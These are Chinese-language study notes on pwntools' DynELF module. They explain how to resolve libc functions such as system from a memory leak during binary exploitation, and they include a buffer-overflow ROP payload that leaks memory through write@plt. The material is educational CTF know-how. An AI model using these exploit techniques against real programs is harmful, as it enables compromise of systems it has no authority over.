

- [[#DynELF应用示例|DynELF应用示例]]
- [[#DynELF使用方法|DynELF使用方法]]
	- [[#DynELF使用方法#第一步，实现一个leak函数|第一步，实现一个leak函数]]
	- [[#DynELF使用方法#第二步，初始化DynELF对象|第二步，初始化DynELF对象]]
	- [[#DynELF使用方法#第三步，查找函数地址|第三步，查找函数地址]]
- [[#注意事项|注意事项]]
- [[#详细讲解DynELF的用武之地|详细讲解DynELF的用武之地]]
	- [[#详细讲解DynELF的用武之地#再深入一点：DynELF 的"真正"用途|再深入一点：DynELF 的"真正"用途]]
		- [[#再深入一点：DynELF 的"真正"用途#1. 连 GOT 表都泄露不了的时候|1. 连 GOT 表都泄露不了的时候]]
		- [[#再深入一点：DynELF 的"真正"用途#2. 泄露的目标不是函数，而是其他数据结构|2. 泄露的目标不是函数，而是其他数据结构]]
		- [[#再深入一点：DynELF 的"真正"用途#3. 不想维护 libc 数据库|3. 不想维护 libc 数据库]]
- [[#所以 DynELF 的正确使用姿势|所以 DynELF 的正确使用姿势]]




# 概念

DynELF是pwntools中专门用来  **应对没有libc情况**  的漏洞利用模块，在提供一个目标程序任意地址内存泄漏函数的情况下，可以解析任意加载库的任意符号地址。本文将对其技术原理进行介绍，其中涉及ELF文件中的hash表、动态符号表、字符串表、Dynamic段，以及link_map结构等内容。


# DynELF应用示例

```python
# 假设一个本地程序或者远程连接
p = process('./pwnme')

# Declare a function that takes a single address, and
# leaks at least one byte at that address.
def leak(address):
    data = p.read(address, 4)
    log.debug("%#x => %s", address, enhex(data or ''))
    return data

# For the sake of this example, let's say that we
# have any of these pointers.  One is a pointer into
# the target binary, the other two are pointers into libc
main   = 0xfeedf4ce
libc   = 0xdeadb000
system = 0xdeadbeef

# With our leaker, and a pointer into our target binary,
# we can resolve the address of anything.
#
# We do not actually need to have a copy of the target
# binary for this to work.
d = DynELF(leak, main)
assert d.lookup(None,     'libc') == libc
assert d.lookup('system', 'libc') == system

# However, if we *do* have a copy of the target binary,
# we can speed up some of the steps.
d = DynELF(leak, main, elf=ELF('./pwnme'))
assert d.lookup(None,     'libc') == libc
assert d.lookup('system', 'libc') == system

# Alternately, we can resolve symbols inside another library,
# given a pointer into it.
d = DynELF(leak, libc + 0x1234)
assert d.lookup('system')      == system
```


# DynELF使用方法

## 第一步，实现一个leak函数

```python
def leak(address):
    # 构造ROP链，调用 write(1, address, 4) 来泄露出 address 处的4字节数据
    # 注意返回地址要能恢复程序执行，比如指向程序入口 _start
    payload = b'A'*padding_len
    payload += p32(write_plt)   # 或 p64
    payload += p32(start_addr)  # 调用后返回，保证leak可多次使用
    payload += p32(1)           # fd = 1 (stdout)
    payload += p32(address)     # 要泄漏的地址
    payload += p32(4)           # 读取4字节
    p.send(payload)
    data = p.recv(4)            # 接收返回的数据
    return data
```

## 第二步，初始化DynELF对象

将leak函数和一个指向目标模块的指针（如目标程序或libc）传入，创建对象，若手头有目标程序的elf文件，一并提供，能显著加快解析速度

```python
from pwn import *
# 假设 p 是 remote或process对象，elf 是 ELF('./vuln')
d = DynELF(leak, pointer=某个程序内地址, elf=elf)
```

pointer：定位锚点，必须是想要解析的库（libc）中，任何一个已知函数在内存中的实际地址

获取pointer的方法：
- 通过ELF文件获取（最简单）：
	```python
	elf = ELF('./vuln')
	# 将 elf.symbols 中的任何一个函数地址作为 pointer
	d = DynELF(leak, pointer=elf.symbols['puts'], elf=elf)
	# 或者直接用 elf.address（即程序的基址）
	d = DynELF(leak, pointer=elf.address, elf=elf)
	```
- 通过泄露的GOT表地址（最常用）：
	```python
	# 假设你通过 puts 泄露了 read 的 got 表，得到了它的实际地址 read_got_addr
	d = DynELF(leak, pointer=read_got_addr, elf=elf)
	```
- 通过栈上残留的返回地址（高级）：
	泄露栈上某个返回地址（它通常指向 libc 或程序内部）



## 第三步，查找函数地址

使用 `lookup` 方法查找需要的符号地址，第一个是函数名，第二个指定从哪个库查找，若省略库名，则从pointer指向的库中查找

```python
system_addr = d.lookup('system', 'libc')
# 如果省略库名，则在 pointer 指向的库中查找
# read_addr = d.lookup('read')
```

# 注意事项

- `leak` 需稳定：`DynELF`内部会多次调用`leak`，你的利用链必须能保证程序在每次泄漏后都能恢复或重新开始运行，不会崩溃

- 处理 `puts` 的截断：如果用 `puts` 泄漏，需要自行处理`\x00`截断问题，通常使用循环逐字节接收并判断结束符



# 详细讲解DynELF的用武之地

**场景 A（用 LibcSearcher）**：

```python
# 你知道这是 puts 的地址
puts_real = 0xf7e3a940
libc = LibcSearcher('puts', puts_real)  # 查到了！
```

**场景 B（DynELF 的用武之地）**：

```python
# 假设你在栈上找到一个地址：0xf7e3a940
# 但不知道它属于哪个函数，只知道它在 libc 范围内
# 这时没法去网站搜，因为不知道函数名

d = DynELF(leak, pointer=0xf7e3a940)
# DynELF 能通过读内存里的符号表，告诉你：
# "这个地址附近是 libc，里面有 system，地址是 0xf7e3d000"
```


## 再深入一点：DynELF 的"真正"用途

### 1. 连 GOT 表都泄露不了的时候

有些程序：

- 没有输出函数（`puts`、`printf` 都没有）
    
- 或者你无法调用它们
    
- 但你能通过其他方式（如格式化字符串）**任意读内存**
    

此时你**不知道读出来的数据对应哪个函数**，DynELF 可以帮你"识别"。


### 2. 泄露的目标不是函数，而是其他数据结构

```python
# 比如你从堆上读了一个地址
heap_ptr = 0x55555555a000  # 指向某个结构体

# 你想知道这个地址属于哪个库？是 libc 还是 ld？
# DynELF 可以通过读相邻内存帮你判断
```


### 3. 不想维护 libc 数据库

LibcSearcher 需要本地有 libc 数据库，且需要联网更新。  
DynELF **不需要任何本地 libc 文件**，完全靠远程内存解析，适合离线环境。


# 所以 DynELF 的正确使用姿势

|情况|推荐方案|
|---|---|
|能泄露 GOT，知道函数名|**LibcSearcher**（快、简单）|
|能任意读内存，但不知读的是啥|**DynELF**（帮你识别）|
|本地有 libc 文件|直接算偏移（最快）|
|离线环境，没 libc 数据库|**DynELF**（纯远程解析）|
|需要解析的函数不在 GOT 表里|**DynELF**（从 libc 符号表读）|


那我要找puts，也就是说我泄露地址，而且我知道这个地址是在libc中的，不过不用管libc基址，然后就把这个地址传参给这个类，接着写leak函数，然后我需要找对应的函数比如system，就用lookup加上对应的程序对应的libc就可以获得地址了